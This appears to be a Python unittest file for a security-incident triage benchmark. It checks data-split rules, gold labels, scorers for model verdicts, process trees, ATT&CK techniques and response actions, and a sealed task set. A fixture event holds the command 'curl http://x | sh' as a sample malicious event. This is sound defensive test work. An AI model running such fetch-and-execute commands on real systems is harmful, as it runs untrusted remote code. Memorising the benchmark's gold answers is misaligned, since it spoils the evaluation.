"""D-206: basic task set v2 — data rule, seal, selection and the T1-T5 scorers (no model)."""
import json
import os
import shutil
import tempfile
import unittest

from sentinelai import basic_tasks_v2 as B
from sentinelai import policy as P
from tests._private import requires

E = lambda i, ts, **kw: dict({"event_id": i, "ts_ns": ts}, **kw)   # noqa: E731
EVENTS = {"e1": E("e1", 1, exe="/usr/bin/curl", cmdline="curl http://x | sh"),
          "e2": E("e2", 2, exe="/bin/sh"),
          "e3": E("e3", 3, exe="/usr/bin/python3"),
          "e4": E("e4", 3, exe="/bin/true")}
INC = {"incident_id": "a" * 16, "event_ids": ["e1", "e2", "e3", "e4"], "falco_alert_ids": ["f1"],
       "proc_ids": ["p0", "p1", "p2"]}
PROCS = {"p0": {"parent_proc_id": None}, "p1": {"parent_proc_id": "p0"}, "p2": {"parent_proc_id": "p1"}}


class DataRule(unittest.TestCase):
    def test_holdout_and_test_runs_refused(self):
        roles = {"e1_custom_20261021_004157_e4pilot": "val", "rc4": "test", "ok": "train", "v": "val"}
        self.assertIn("used holdout", B.run_refusal("e1_custom_20261021_004157_e4pilot", roles))
        self.assertIn("not a DEV role", B.run_refusal("rc4", roles))
        self.assertIn("not a DEV role", B.run_refusal("e1_custom_20261127_112324_h2x", roles))
        self.assertIsNone(B.run_refusal("ok", roles))
        self.assertEqual(B.eligible_runs(roles), ["ok", "v"])

    def test_every_used_holdout_is_excluded(self):
        for r in ("e1_custom_20261021_003911_pilot", "e1_custom_20261021_004157_e4pilot", "e1_custom_20261021_011709_e4",
                  "e1_custom_20261125_213235_e9", "e1_custom_20261127_112324_h2"):
            self.assertIn(r, B.EXCLUDED_RUNS)


class Gold(unittest.TestCase):
    def test_edges_inside_incident_only(self):
        self.assertEqual(B.gold_edges(INC, PROCS), [["p0", "p1"], ["p1", "p2"]])

    def test_key_events_first_per_technique_in_time_order(self):
        self.assertEqual(B.gold_key_events(INC, EVENTS), ["e1", "e2", "e3"])   # T1059.004 first at e1 (curl | sh)

    def test_insufficient_definition(self):
        quiet = {"event_ids": ["e4"], "falco_alert_ids": []}
        self.assertTrue(B.is_insufficient(quiet, EVENTS))
        self.assertFalse(B.is_insufficient(dict(quiet, falco_alert_ids=["f"]), EVENTS))
        self.assertFalse(B.is_insufficient({"event_ids": ["e1"], "falco_alert_ids": []}, EVENTS))
        self.assertFalse(B.is_insufficient({"event_ids": [], "falco_alert_ids": []}, EVENTS))


class Scorers(unittest.TestCase):
    task = {"gold_verdict": "malicious"}

    def test_t1(self):
        self.assertTrue(B.score_t1({"verdict": "malicious", "evidence": ["e1"]}, self.task, INC)["pass"])
        self.assertFalse(B.score_t1({"verdict": "benign", "evidence": ["e1"]}, self.task, INC)["pass"])
        self.assertFalse(B.score_t1({"verdict": "malicious", "evidence": []}, self.task, INC)["pass"])
        r = B.score_t1({"verdict": "malicious", "evidence": ["e1", "zz"]}, self.task, INC)
        self.assertFalse(r["pass"])
        self.assertEqual(r["foreign_events"], 1)
        self.assertTrue(B.t1_from_d({"utility_d": True})["pass"])
        self.assertFalse(B.t1_from_d({"utility_d": False})["pass"])

    def test_order_concordance(self):
        self.assertEqual(B.order_concordance(["e1", "e2", "e3"], EVENTS), 1.0)
        self.assertEqual(B.order_concordance(["e3", "e2", "e1"], EVENTS), 0.0)
        self.assertIsNone(B.order_concordance(["e3", "e4"], EVENTS))          # equal ts: not comparable
        self.assertIsNone(B.order_concordance(["e1"], EVENTS))

    def test_t2(self):
        gold = B.t2_gold(INC, PROCS, EVENTS)
        good = {"edges": [["p0", "p1"], ["p1", "p2"]], "timeline": ["e1", "e2", "e3"]}
        r = B.score_t2(good, gold, INC, EVENTS)
        self.assertTrue(r["pass"])
        self.assertEqual((r["edge_precision"], r["edge_recall"], r["edge_f1"]), (1.0, 1.0, 1.0))
        fab = dict(good, edges=good["edges"] + [["p2", "p0"]])
        self.assertFalse(B.score_t2(fab, gold, INC, EVENTS)["pass"])           # a fabricated edge
        self.assertFalse(B.score_t2(dict(good, timeline=["e2", "e1", "e3"]), gold, INC, EVENTS)["pass"])
        self.assertFalse(B.score_t2(dict(good, timeline=["e1", "e2", "zz"]), gold, INC, EVENTS)["pass"])
        self.assertFalse(B.score_t2({}, gold, INC, EVENTS)["pass"])

    def test_t3(self):
        t = {"gold_attack": {"required": ["T1105"], "accepted": ["T1105", "T1059.004"]}}
        cat = {"T1105", "T1059.004", "T1620"}
        ok = {"techniques": [{"id": "T1105", "evidence": ["e1"]}, {"id": "T1059.004", "evidence": ["e2"]}]}
        self.assertTrue(B.score_t3(ok, t, EVENTS, cat)["pass"])
        miss = B.score_t3({"techniques": [{"id": "T1059.004", "evidence": ["e2"]}]}, t, EVENTS, cat)
        self.assertEqual(miss["technique_recall"], 0.0)
        extra = B.score_t3({"techniques": ok["techniques"] + [{"id": "T1620", "evidence": ["e1"]}]}, t, EVENTS, cat)
        self.assertFalse(extra["pass"])
        self.assertEqual(extra["unsupported_h7"], ["T1620"])                    # no cited event shows memfd
        fab = B.score_t3({"techniques": [{"id": "T1105", "evidence": ["e1"]}, {"id": "T1059.000"}]}, t, EVENTS, cat)
        self.assertEqual(fab["fabricated"], ["T1059.000"])
        h7 = B.score_t3({"techniques": [{"id": "T1105", "evidence": ["e3"]}]}, t, EVENTS, cat)
        self.assertEqual(h7["unsupported_h7"], ["T1105"])
        self.assertFalse(B.score_t3({}, t, EVENTS, cat)["pass"])

    def test_t4_catalogue_is_n3_clean(self):
        for a in B.RESPONSE_ACTIONS:
            self.assertIsNone(P.hard_family(a), a)
            self.assertEqual(B.action_status(a), "ALLOWED")
        for a in B.DESTRUCTIVE + ("add_exception", "disable_rule", "run_shell", "escalate_to_human", "Kill-Process"):
            self.assertEqual(B.action_status(a), "FORBIDDEN", a)
        self.assertEqual(B.action_status("reboot_everything"), "OUT_OF_POLICY")

    def test_t4(self):
        mal = {"gold_response": B.T4_GOLD["malicious"]}
        ben = {"gold_response": B.T4_GOLD["benign"]}
        self.assertTrue(B.score_t4({"actions": ["handoff_to_analyst", "collect_forensics"]}, mal)["pass"])
        r = B.score_t4({"actions": ["handoff_to_analyst", "kill_process"]}, mal)
        self.assertFalse(r["pass"])
        self.assertEqual(r["forbidden"], ["kill_process"])
        self.assertFalse(B.score_t4({"actions": ["handoff_to_analyst", "close_as_benign"]}, mal)["appropriate"])
        self.assertTrue(B.score_t4({"actions": ["Close-As-Benign"]}, ben)["pass"])     # folded like N3
        self.assertFalse(B.score_t4({"actions": ["isolate_container_pending_approval", "no_action"]}, ben)["pass"])
        self.assertFalse(B.score_t4({"actions": []}, ben)["pass"])
        self.assertFalse(B.score_t4({"actions": ["no_action", "something_new"]}, ben)["policy_ok"])

    def test_t5(self):
        t = {"gold_verdict": "malicious", "dual_gold": False}
        good = {"verdict": "malicious", "claims": [{"text": "x", "evidence": ["e1"]}] * 5}
        self.assertTrue(B.score_t5(good, t, INC)["pass"])
        one_bad = dict(good, claims=good["claims"][:4] + [{"text": "y", "evidence": []}])
        self.assertEqual(B.score_t5(one_bad, t, INC)["unsupported_rate"], 0.2)
        self.assertTrue(B.score_t5(one_bad, t, INC)["pass"])                         # <= 0.2
        two_bad = dict(good, claims=good["claims"][:3] + [{"text": "y", "evidence": ["zz"]},
                                                          {"text": "z", "evidence": ["e1"], "codes": ["H7"]}])
        self.assertFalse(B.score_t5(two_bad, t, INC)["pass"])
        dual = {"gold_verdict": "benign", "dual_gold": True}
        for v, ok in (("benign", True), ("inconclusive", True), (P.VERDICT_INSUFFICIENT, True), ("malicious", False)):
            self.assertEqual(B.score_t5(dict(good, verdict=v), dual, INC)["pass"], ok, v)
        self.assertTrue(B.score_t5(dict(good, verdict="malicious"), dual, INC)["overclaim"])
        self.assertFalse(B.score_t5({"verdict": "malicious", "claims": []}, t, INC)["pass"])

    def test_aggregate_and_not_producible(self):
        rows = [{"task_id": "a", "kind": "T1", "score": {"pass": True}},
                {"task_id": "a", "kind": "T1", "score": {"pass": False}},
                {"task_id": "b", "kind": "T1", "score": {"pass": False}},
                {"task_id": "c", "kind": "T2", "score": B.NOT_PRODUCIBLE}]
        g = B.aggregate(rows)
        self.assertEqual((g["T1"]["n_tasks"], g["T1"]["k_pass_majority"], g["T1"]["mean_pass"]), (2, 1, 0.25))
        self.assertEqual((g["T2"]["k_pass_majority"], g["T2"]["not_producible_tasks"]), (0, 1))
        self.assertIsNone(g["T5"]["wilson_majority"])
        self.assertEqual(B.wilson(0, 4), [0.0, 0.4899])


class Selection(unittest.TestCase):
    def cands(self, n=40):
        fams = list(B.ATTACK_MAP) + ["/dev/shm"]
        out = []
        for i in range(n):
            f = fams[i % len(fams)]
            req = B.ATTACK_MAP.get(f, {"required": []})["required"]
            out.append({"incident_id": f"{i:016x}", "run_id": "r", "verdict": "malicious", "family": f, "n_edges": 3,
                        "key": ["e"], "insufficient": False, "shown": list(req)})
            out.append({"incident_id": f"b{i:015x}", "run_id": "r", "verdict": "benign", "family": None, "n_edges": 0,
                        "key": [], "insufficient": i % 2 == 0, "shown": []})
        return out

    def test_deterministic_balanced_no_reuse(self):
        a, b = B.select(self.cands()), B.select(list(reversed(self.cands())))
        self.assertEqual(a, b)
        self.assertEqual(len(a), 15)
        self.assertEqual({k: sum(t["kind"] == k for t in a) for k in B.KINDS}, {k: 3 for k in B.KINDS})
        self.assertEqual(len({t["incident_id"] for t in a}), 15)
        t3 = [t for t in a if t["kind"] == "T3"]
        self.assertEqual(len({t["gold_family"] for t in t3}), 3)
        self.assertTrue(all(t["prompt_vi"] is None and t["prompt_en"] for t in a))
        self.assertEqual(sum(t.get("dual_gold") is True for t in a), 1)

    def test_short_pool_raises(self):
        with self.assertRaises(ValueError):
            B.select(self.cands(2))


class SealedDevV2(unittest.TestCase):
    def test_committed_set_passes_without_out(self):
        self.assertEqual(B.check(), [])

    def test_tamper_detected(self):
        with tempfile.TemporaryDirectory() as d:
            dst = os.path.join(d, "dev_v2")
            shutil.copytree(B.DEST, dst)
            p = os.path.join(dst, "tasks.jsonl")
            with open(p, encoding="utf-8") as fh:
                rows = [json.loads(x) for x in fh]
            rows[0]["gold_verdict"] = "benign"
            with open(p, "w", encoding="utf-8") as fh:
                fh.writelines(json.dumps(r) + "\n" for r in rows)
            self.assertIn("tasks.jsonl sha256 != TASKS.SHA256", B.check(dst))

    def test_build_refuses_overwrite(self):
        with self.assertRaises(FileExistsError):
            B.build("does-not-matter", B.DEST)

    def test_manifest_records_sources(self):
        with open(os.path.join(B.DEST, "MANIFEST.json"), encoding="utf-8") as fh:
            m = json.load(fh)
        self.assertEqual(m["decision"], "D-206")
        self.assertEqual(len(m["sources"]), m["n_tasks"])
        self.assertFalse(set(m["eligible_runs"]) & set(B.EXCLUDED_RUNS))
        self.assertFalse(set(m["eligible_runs"]) & set(m["test_role_runs_refused"]))

    @requires("out_split", "out_timeline")
    def test_gold_recomputed_from_out(self):
        self.assertEqual(B.check(out=os.path.join(B.HERE, "out")), [])

    def test_attack_map_in_pinned_catalogue(self):
        att = os.path.join(B.HERE, "rag", "raw", "attack_enterprise")
        if not os.path.exists(att):
            self.skipTest("pinned ATT&CK not present (public copy: rag/raw is git-ignored)")
        from sentinelai.rule_quality import attack_names
        cat = set(attack_names(att))
        for fam, m in B.ATTACK_MAP.items():
            self.assertFalse(set(m["accepted"]) - cat, fam)
            self.assertLessEqual(set(m["required"]), set(m["accepted"]))


if __name__ == "__main__":
    unittest.main()
